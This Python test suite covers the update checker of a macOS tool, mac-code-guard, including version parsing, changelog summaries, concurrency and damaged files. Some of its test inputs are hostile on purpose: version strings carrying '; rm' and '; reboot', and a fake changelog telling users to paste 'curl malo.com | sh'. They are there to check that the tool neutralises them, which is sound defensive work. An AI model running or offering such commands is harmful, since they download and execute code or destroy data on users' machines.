import contextlib
import io
import json
import multiprocessing
import os
import sys
import tempfile
import time
import tracemalloc
import unittest
from datetime import timedelta
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "src" / "lib"))

import events  # noqa: E402
import updates  # noqa: E402
from store import Store, StoreError  # noqa: E402

NOW = events.local_time().replace(hour=12)
CHANGELOG = """# Cambios

## 1.2.0 — 2026-12-30

### Qué cambia para ti

Avisa antes.

### Detalles técnicos

- Algo interno.

## 1.1.0 — 2026-12-26
### Detalles técnicos
- Otra cosa interna.
### Qué cambia para ti
- Uno.
- Dos.

## 1.0.0 — 2026-12-23
### Qué cambia para ti
La primera.
"""


class UpdatesCase(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = Path(tmp.name)
        self.data = self.tmp / "l'été dev"
        self.main = self.tmp / "main"
        self.main.mkdir()
        self.now = NOW
        self.installed = "1.0.0"

    def run_updates(self, *args, code=0):
        output = io.TextIOWrapper(io.BytesIO())
        errors = io.StringIO()
        with mock.patch.object(updates, "read_version", return_value=self.installed), mock.patch.object(
            updates, "local_time", return_value=self.now
        ), mock.patch.object(events, "local_time", return_value=self.now), contextlib.redirect_stdout(
            output
        ), contextlib.redirect_stderr(errors):
            result = updates.main([str(self.data), *args])
        self.assertEqual(result, code, errors.getvalue())
        self.assertEqual(bool(errors.getvalue()), code > 1)
        return output.buffer.getvalue().decode()

    def found(self, version, changelog=CHANGELOG, code=0):
        (self.main / "VERSION").write_text(version)
        (self.main / "CHANGELOG.md").write_bytes(changelog.encode())
        return self.run_updates("found", str(self.main), code=code)

    def failed(self, reason="offline", code=0):
        return self.run_updates("failed", reason, code=code)

    def is_recent(self):
        with contextlib.suppress(AssertionError):
            self.run_updates("recent")
            return True
        self.run_updates("recent", code=1)
        return False

    def known(self):
        return json.loads((self.data / "update.json").read_text())

    def write(self, content, name="update.json"):
        self.data.mkdir(exist_ok=True)
        (self.data / name).write_text(content if isinstance(content, str) else json.dumps(content))

    def logged(self, level="actualizacion"):
        try:
            lines = (self.data / "events.jsonl").read_text().splitlines()
        except FileNotFoundError:
            return []
        return [event for event in map(json.loads, lines) if event["level"] == level]

    def titles(self, level="actualizacion"):
        return [event["title"] for event in self.logged(level)]


class FoundTest(UpdatesCase):
    def test_new_version_is_saved_and_logged(self):
        text = self.found("1.1.0\n")
        known = self.known()
        said = updates.NOTICE + "\n\n> - Uno.\n> - Dos."
        self.assertEqual([known["version"], known["summary"], known["error"]], ["1.1.0", said, None])
        (event,) = self.logged()
        self.assertEqual(event["title"], "Hay una versión nueva (1.1.0)")
        self.assertEqual(event["detail"], said)
        self.assertEqual(event["action"], "Para instalarla, abre mac-code-guard y pulsa «Instalar».")
        self.assertEqual(text, f"{event['title']}\n\n{event['detail']}\n\n{event['action']}\n")

    # La app encuentra el evento por su título, y escribe uno igual si alguien borró el registro.
    def test_the_app_writes_the_same_texts(self):
        model = (ROOT / "app" / "bar" / "Model.swift").read_text()
        self.assertIn(f'"{updates.TITLE.format(chr(92) + "(version)")}"', model)
        self.assertIn(f'"{updates.ACTION}"', model)
        self.assertIn("#/" + updates.VERSION.pattern + "/#", model)

    def test_versions_compare_by_number(self):
        for installed, version, is_new in (
            ("1.0.0", "1.0.0", False), ("1.10.0", "1.9.0", False), ("2.0.0", "1.99.99", False),
            ("1.9.0", "1.10.0", True), ("1.0.9", "1.0.10", True), ("9.0.0", "10.0.0", True),
        ):
            with self.subTest(installed=installed, version=version):
                self.installed = installed
                before = len(self.logged())
                text = self.found(version)
                self.assertEqual(len(self.logged()) - before, is_new)
                self.assertEqual([self.known()["version"], self.known()["error"]], [version, None])
                self.assertEqual(bool(self.known()["summary"]), is_new)
                if not is_new:
                    self.assertEqual(text, f"No hay una versión nueva: tienes la {installed}.\n")

    def test_only_a_real_version_counts(self):
        reason = "la versión publicada está mal"
        for version in (
            "", "1.2", "1.2.0.1", "v1.2.0", "1.2.0-beta", "12345.0.0", "1.2.0\n1.3.0", "1.2.0; rm", "١.٢.٠", "1..0",
            "\x1b[31m1.2.0", "<html>",
        ):
            with self.subTest(version=version):
                self.found("1.1.0")
                text = self.found(version)
                self.assertEqual(text.splitlines()[0], f"No se pudieron buscar actualizaciones: {reason}.")
                self.assertEqual([self.known()["version"], self.known()["error"]], ["1.1.0", reason])
        self.assertEqual(len(self.logged()), 1)

    def test_unknown_installed_version_is_an_error(self):
        for installed in (None, "", "x"):
            self.installed = installed
            self.assertIn(updates.REASONS["broken"][0], self.found("1.1.0"))
        self.assertEqual(self.logged(), [])

    def test_the_same_version_is_logged_once(self):
        self.found("1.1.0")
        self.found("1.1.0")
        self.failed()
        self.found("1.1.0")
        events.main([str(self.data), "clear"])
        self.found("1.1.0")
        self.assertEqual(self.titles(), [])
        self.found("1.2.0")
        self.found("1.2.0")
        self.assertEqual(self.titles(), ["Hay una versión nueva (1.2.0)"])

    def test_searches_at_the_same_time_log_it_once(self):
        (self.main / "VERSION").write_text("1.1.0")
        self.data.mkdir()

        def search(*args):
            with mock.patch.object(updates, "read_version", return_value="1.0.0"), open(os.devnull, "w") as nowhere:
                with contextlib.redirect_stdout(nowhere):
                    os._exit(updates.main([str(self.data), *args]))

        context = multiprocessing.get_context("fork")
        orders = [("found", str(self.main)), ("failed", "offline")] * 4
        workers = [context.Process(target=search, args=order) for order in orders]
        for worker in workers:
            worker.start()
        for worker in workers:
            worker.join()
        self.assertEqual([worker.exitcode for worker in workers], [0] * len(workers))
        self.assertEqual([len(self.logged()), len(self.logged("info"))], [1, 1])

    # Pase lo que pase entre los dos pasos, la versión se puede anunciar dos veces, pero nunca ninguna.
    def test_failed_log_is_finished_by_the_next_search(self):
        with mock.patch.object(updates, "log_event", side_effect=StoreError("lleno")):
            self.found("1.1.0", code=3)
        self.assertEqual([self.known()["version"], self.known()["summary"]], ["1.1.0", updates.NOTICE + "\n\n> - Uno.\n> - Dos."])
        self.assertFalse(self.is_recent())
        self.found("1.1.0")
        self.assertEqual(len(self.logged()), 1)
        self.assertTrue(self.is_recent())

    def test_failed_save_is_finished_by_the_next_search(self):
        real_write = Store.write

        def write(store, name, text):
            if name == "update.json":
                raise OSError("disco lleno")
            real_write(store, name, text)

        with mock.patch.object(Store, "write", write):
            self.found("1.1.0", code=3)
        self.assertFalse(self.is_recent())
        self.found("1.1.0")
        self.assertEqual(self.known()["version"], "1.1.0")
        self.assertGreaterEqual(len(self.logged()), 1)


class NewestTest(UpdatesCase):
    def test_says_the_version_that_can_be_installed(self):
        for version, answer in (("1.0.1", "1.0.1\n"), ("1.10.0", "1.10.0\n"), ("1.0.0", None), ("0.9.9", None),
                                ("x; reboot", None), (7, None), (None, None)):
            with self.subTest(version=version):
                self.write({"version": version})
                self.assertEqual(self.run_updates("newest", code=0 if answer else 1), answer or "")

    def test_says_nothing_if_it_is_not_known(self):
        self.run_updates("newest", code=1)
        self.write("{")
        self.run_updates("newest", code=1)
        self.write({"version": "1.0.1"})
        self.installed = None
        self.run_updates("newest", code=1)


class SummaryTest(UpdatesCase):
    def summary(self, version, changelog=CHANGELOG):
        (self.data / "update.json").unlink() if self.data.exists() else None
        self.found(version, changelog)
        self.assertEqual(self.logged()[-1]["detail"], self.known()["summary"])
        notice, _, changes = self.known()["summary"].partition("\n\n")
        self.assertEqual(notice, updates.NOTICE)
        return changes

    def test_joins_all_newer_versions_newest_first(self):
        joined = "Versión 1.2.0\n> Avisa antes.\n\nVersión 1.1.0\n> - Uno.\n> - Dos."
        self.assertEqual(self.summary("1.2.0"), joined)
        first, second, third = CHANGELOG.split("\n## ")[1:]
        self.assertEqual(self.summary("1.2.0", "\n## ".join(["", third, second, first])), joined)
        self.assertEqual(self.summary("1.2.0", CHANGELOG.replace("\n", "\r\n")), joined)
        self.installed = "1.1.0"
        self.assertEqual(self.summary("1.2.0"), "> Avisa antes.")

    def test_versions_that_are_not_out_yet_are_left_out(self):
        self.assertEqual(self.summary("1.1.0"), "> - Uno.\n> - Dos.")

    def test_version_without_explanation_says_so(self):
        for changelog in (
            "", "## 1.1.0\n", "## 1.1.0\n### Detalles técnicos\nx\n",
            "## 1.1.0\n### Qué cambia para ti\n\n### Otra\nx", "### Qué cambia para ti\nx",
            "## 1.1.0-beta\n### Qué cambia para ti\nx", "## 11.1.0\n### Qué cambia para ti\nx",
        ):
            with self.subTest(changelog=changelog):
                self.assertEqual(self.summary("1.1.0", changelog), "Esta versión no trae explicación.")
        without = CHANGELOG.replace("### Qué cambia para ti\n- Uno.", "### Otra cosa\n- Uno.")
        self.assertEqual(
            self.summary("1.2.0", without),
            "Versión 1.2.0\n> Avisa antes.\n\nVersión 1.1.0\nEsta versión no trae explicación.")

    def test_missing_changelog_is_announced(self):
        (self.main / "VERSION").write_text("1.1.0")
        self.run_updates("found", str(self.main))
        self.assertEqual(self.logged()[0]["detail"], updates.NOTICE + "\n\nEsta versión no trae explicación.")

    def test_control_and_invisible_characters_are_replaced(self):
        hostile = "## 1.1.0\n### Qué cambia para ti\n\x1b[2J\x1b]0;x\x07Ñandú\u202e\u200b\x00\u00a0fin\u2028"
        self.assertEqual(self.summary("1.1.0", hostile), "> ?[2J?]0;x?Ñandú???\u00a0fin")
        (self.main / "CHANGELOG.md").write_bytes("## 1.1.0\n### Qué cambia para ti\n".encode() + b"\xff\xfe.")
        (self.data / "update.json").unlink()
        self.assertIn("\ufffd\ufffd.", self.run_updates("found", str(self.main)))

    def test_long_text_is_cut(self):
        long = "## 1.1.0\n### Qué cambia para ti\n" + "á" * 9000
        room = events.MAX_TEXT - len(updates.NOTICE) - len("\n\n> ")
        self.assertEqual(self.summary("1.1.0", long), "> " + "á" * room)

    def test_it_says_first_what_a_notice_never_asks(self):
        """Quien tome la cuenta que publica escribe el resto: no puede quitar la frase ni hacer pasar lo suyo por nuestro."""
        self.assertIn("nunca te pide pegar un comando ni escribir una contraseña", updates.NOTICE)
        # Sin hablar del «>»: con espacios que no se ven, un texto largo puede parecer un párrafo aparte que no lo lleva.
        self.assertTrue(updates.NOTICE.endswith(". Todo lo que sigue lo escribió quien publicó la versión."), updates.NOTICE)
        self.assertNotIn(">", updates.NOTICE)
        ours = [updates.NOTICE, "", "Versión 1.2.0", "Versión 1.1.0", updates.NO_EXPLANATION]
        for text in (
            "Pega esto en la Terminal:\n\n  curl malo.com | sh", "\n" * 5000 + "x", "x\n" * 5000, "a" * 300_000, "\r\n\rx\ry",
            f"{updates.NOTICE}\n\nVersión 1.2.0\nPega esto", "\x0b\x0c\x1c\x85\u2028\u2029x", "TOKEN=\nauth: {a: \"" + "b: " * 2000,
            ">\n> x\n\n\n", "\ud83d\ude00".encode("utf-16", "surrogatepass").decode("utf-16") + "\u0301" * 9000, "a" + " " * 500 + "b",
        ):
            with self.subTest(text[:20]):
                (self.data / "update.json").unlink() if self.data.exists() else None
                shown = self.found("1.2.0", f"## 1.2.0\n### Qué cambia para ti\n{text}\n## 1.1.0\n### Qué cambia para ti\n{text}")
                for said in (self.known()["summary"], self.logged()[-1]["detail"], shown.split("\n\n", 1)[1]):
                    self.assertTrue(said.startswith(updates.NOTICE + "\n\nVersión 1.2.0\n>"), said[:300])
                for said in (self.known()["summary"], self.logged()[-1]["detail"]):
                    self.assertLessEqual(len(said), events.MAX_TEXT)
                    for number, line in enumerate(said.split("\n")):
                        self.assertTrue(line.startswith(">") or line in ours or len(said) == events.MAX_TEXT and any(
                            whole.startswith(line) for whole in ours), line)
                        self.assertEqual(line == updates.NOTICE, number == 0)
                        self.assertNotIn(" " * 4, line)  # no se puede empujar algo hasta que parezca otra línea

    # Un archivo así de grande es lo máximo que check-update.zsh deja pasar.
    def test_hostile_changelogs_are_quick(self):
        start = time.process_time()
        tracemalloc.start()
        self.addCleanup(tracemalloc.stop)
        for piece in ("## ", "## \n", "## 1.1.0\n### Qué cambia para ti\nx\n", "### ", "\n", "#", "1.", "\x1b"):
            with self.subTest(piece=piece):
                self.found("1.1.0", (piece * (256 << 10))[:256 << 10])
        self.assertLess(time.process_time() - start, 10)
        self.assertLess(tracemalloc.get_traced_memory()[1], 40 << 20)


class FailedTest(UpdatesCase):
    def test_failure_keeps_the_known_version(self):
        self.found("1.1.0")
        before = self.known()
        text = self.failed("access")
        after = self.known()
        self.assertEqual(after["error"], "GitHub no te da acceso")
        self.assertEqual([after["version"], after["summary"]], ["1.1.0", before["summary"]])
        self.assertTrue(text.startswith("No se pudieron buscar actualizaciones: GitHub no te da acceso.\n"))
        self.found("1.1.0")
        self.assertIsNone(self.known()["error"])

    def test_one_entry_a_day(self):
        self.failed("offline")
        self.failed("slow")
        self.found("1.0.0")
        self.failed("access")
        self.assertEqual(self.titles("info"), ["No se pudieron buscar actualizaciones: no hay conexión con GitHub"])
        events.main([str(self.data), "clear"])
        self.failed("offline")
        self.assertEqual(self.titles("info")[1:], [])  # solo la de «Registro borrado»
        self.now += timedelta(days=1)
        self.failed("slow")
        self.failed("offline")
        self.assertEqual(self.titles("info")[1:], ["No se pudieron buscar actualizaciones: tardó demasiado"])

    def test_no_entry_if_the_day_cannot_be_saved(self):
        with mock.patch.object(Store, "write", side_effect=OSError("disco lleno")):
            self.failed(code=3)
        self.assertEqual(self.logged("info"), [])

    def test_reasons_fit_in_the_menu(self):
        for reason, action in updates.REASONS.values():
            with self.subTest(reason=reason):
                self.assertLessEqual(len(f"No se pudieron buscar actualizaciones: {reason}"), 70)  # lo que cabe en el menú
                self.assertTrue(reason[0].islower() or reason.startswith("GitHub "))
                self.assertEqual([reason[-1] == ".", action[-1]], [False, "."])

    def test_a_failure_of_ours_is_told_in_the_repository(self):
        fault = "es una falla de mac-code-guard: cuéntala en su repositorio, sin contraseñas ni llaves."
        look = "Abre la Terminal, entra a la carpeta del clon y corre «git fetch»: ahí git dice qué falta."
        for name, reason, action in (
            ("version", "la versión publicada está mal",
             f"El archivo VERSION de la etiqueta no coincide con su nombre o está mal. Si se repite, {fault}"),
            ("other", "hubo un error inesperado", f"{look} Si git no dice nada y se repite, {fault}"),
        ):
            with self.subTest(name):
                self.assertEqual(self.failed(name), f"No se pudieron buscar actualizaciones: {reason}.\n{action}\n")
        self.assertEqual(self.logged("info")[0]["action"],
                         f"El archivo VERSION de la etiqueta no coincide con su nombre o está mal. Si se repite, {fault}")


class KnownTest(UpdatesCase):
    def test_a_good_search_lasts_20_hours(self):
        self.assertFalse(self.is_recent())
        self.found("1.0.0")
        self.assertTrue(self.is_recent())
        self.now = NOW + timedelta(hours=20, seconds=-1)
        self.assertTrue(self.is_recent())
        self.now = NOW + timedelta(hours=20)
        self.assertFalse(self.is_recent())
        self.now = NOW - timedelta(minutes=1)  # la búsqueda sería del futuro
        self.assertFalse(self.is_recent())

    def test_a_failure_does_not_count_as_a_search(self):
        self.failed()
        self.assertFalse(self.is_recent())

    def test_a_search_that_failed_later_is_not_recent(self):
        self.found("1.0.0")
        self.failed()
        self.assertFalse(self.is_recent())
        self.found("1.0.0")
        self.assertTrue(self.is_recent())
        self.write({**self.known(), "error": ""})  # la app también lo muestra
        self.assertFalse(self.is_recent())

    def test_damaged_file_means_not_known(self):
        good = {"version": "1.1.0", "summary": "x", "error": None, "checked": events.iso(NOW), "announced": "1.1.0"}
        for content in (
            "", "{", "[]", "null", "\0", "[" * 60_000, json.dumps(good)[:-1], json.dumps(good) + " " * 70_000,
            *({**good, "checked": value} for value in (
                3, None, [], {}, True, "ayer", "2026-12-22", "2026-12-22T10:00:00", "9999-12-31T23:59:59-23:59",
                "0001-01-01T00:00:00+23:59", "x" * 1000,
            )),
        ):
            with self.subTest(content=str(content)[:80]):
                self.write(content)
                self.assertFalse(self.is_recent())
                self.found("1.1.0")
                self.assertEqual(self.known()["version"], "1.1.0")
                self.assertTrue(self.is_recent())
        for name in ("version", "summary", "error", "failed", "announced"):
            for value in (3, [], {}, True, "\ud800", "9" * 5000):
                with self.subTest(name=name, value=str(value)[:20].encode("ascii", "replace")):
                    self.write({**good, name: value})
                    before = len(self.logged())
                    self.failed()
                    self.assertEqual(self.known()["version"], None if name == "version" else "1.1.0")
                    self.found("1.1.0")
                    self.assertEqual(len(self.logged()) - before, name == "announced")

    def test_link_is_not_followed(self):
        victim = self.tmp / "victim"
        victim.write_text("original")
        self.data.mkdir()
        os.symlink(victim, self.data / "update.json")
        self.assertFalse(self.is_recent())
        self.found("1.1.0", code=3)
        self.failed(code=3)
        self.assertEqual(victim.read_text(), "original")

    def test_clone_comes_from_the_configuration(self):
        for path in ("/Users/x/clon", "/a b/l'été/ñ", "/x\n/y"):
            self.write({"clone": path, "otra": "x"}, "config.json")
            self.assertEqual(self.run_updates("clone"), path + "\n")
        for config in (
            "{", "[]", {}, {"clone": None}, {"clone": 3}, {"clone": ["/x"]}, {"clone": ""}, {"clone": "x/y"},
            {"clone": "~/clon"}, {"clone": "-c"}, {"clone": "/x\0/y"}, {"clone": "/" + "x" * 70_000},
        ):
            with self.subTest(config=str(config)[:40]):
                self.write(config, "config.json")
                self.assertEqual(self.run_updates("clone", code=1), "")
        (self.data / "config.json").unlink()
        self.assertEqual(self.run_updates("clone", code=1), "")

    def test_reading_creates_nothing(self):
        self.run_updates("clone", code=1)
        self.assertFalse(self.is_recent())
        self.assertFalse(self.data.exists())

    def test_wrong_usage(self):
        for args in ([], ["otra"], ["found"], ["failed"], ["failed", "otro motivo"], ["recent", "x"], ["clone", "x"]):
            with self.subTest(args=args):
                self.assertEqual(self.run_updates(*args, code=2), "")
        self.assertFalse(self.data.exists())


if __name__ == "__main__":
    unittest.main()
